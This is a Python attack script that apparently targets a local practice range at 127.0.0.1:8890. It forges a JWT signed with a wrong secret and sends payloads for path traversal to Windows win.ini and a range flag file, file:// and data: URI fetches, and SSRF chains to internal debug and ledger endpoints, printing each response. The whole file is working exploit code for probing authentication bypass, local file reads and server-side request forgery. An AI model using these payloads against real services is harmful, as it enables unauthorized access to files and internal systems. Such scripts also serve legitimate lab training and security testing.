# -*- coding: utf-8 -*-
import json, urllib.request, urllib.error, base64, hmac, hashlib, time
BASE = "http://127.0.0.1:8890"
def b64u(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")
def forge():
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps({"sub":"recon_probe","role":"user","tenant":"t1","exp":int(time.time())+3600},separators=(",",":")).encode())
    sig = b64u(hmac.new(b"wrong-secret",f"{h}.{p}".encode(),hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
TOK = forge()
def req(path, headers=None):
    hdrs = {"User-Agent":"recon/1.0"}
    if headers: hdrs.update(headers)
    r = urllib.request.Request(BASE+path, headers=hdrs)
    try:
        with urllib.request.urlopen(r, timeout=8) as resp:
            return resp.status, resp.read(1500).decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(800).decode("utf-8","replace")
    except Exception as e:
        return -1, str(e)
A = {"Authorization":"Bearer "+TOK}
tests = [
 ("media abs path C:\\Windows\\win.ini", "/media/C:%5CWindows%5Cwin.ini", None),
 ("media traversal to data/range_level.txt", "/media/..%2f..%2f..%2f..%2fdata%2frange_level.txt", None),
 ("fetch file:// (expect 400 at L5)", "/api/fetch?url=" + urllib.parse.quote("file:///C:/Windows/win.ini"), A),
 ("fetch UPPER HTTP:// internal/debug", "/api/fetch?url=" + urllib.parse.quote("HTTP://127.0.0.1:8890/api/internal/debug"), A),
 ("fetch lower http internal/debug (SSRF chain)", "/api/fetch?url=" + urllib.parse.quote("http://127.0.0.1:8890/api/internal/debug"), A),
 ("fetch data: uri", "/api/fetch?url=" + urllib.parse.quote("data:text/plain,hello"), A),
 ("fetch /__ledger via SSRF", "/api/fetch?url=" + urllib.parse.quote("http://127.0.0.1:8890/__ledger"), A),
]
for name, p, h in tests:
    st, txt = req(p, h)
    print(f"[{st}] {name} -> {' '.join(txt.split())[:260]}")
